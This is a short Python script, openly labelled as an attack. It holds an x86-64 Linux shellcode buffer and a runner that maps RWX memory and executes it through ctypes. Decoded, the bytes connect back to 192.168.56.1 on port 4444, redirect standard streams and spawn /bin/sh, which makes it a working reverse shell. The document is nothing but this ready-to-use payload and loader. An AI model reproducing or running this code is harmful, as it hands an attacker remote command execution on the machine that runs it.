buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x11\x5c\xc0\xa8\x38\x01"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

import ctypes, mmap

print("[attack] shellcode_runner: mapping RWX and executing")
mem = mmap.mmap(-1, len(buf), prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC)
mem.write(buf)
addr = ctypes.addressof(ctypes.c_char.from_buffer(mem))
f = ctypes.CFUNCTYPE(None, ctypes.c_void_p)(addr)
f(None)
print("[attack] shellcode returned (would not happen for reverse shell)")
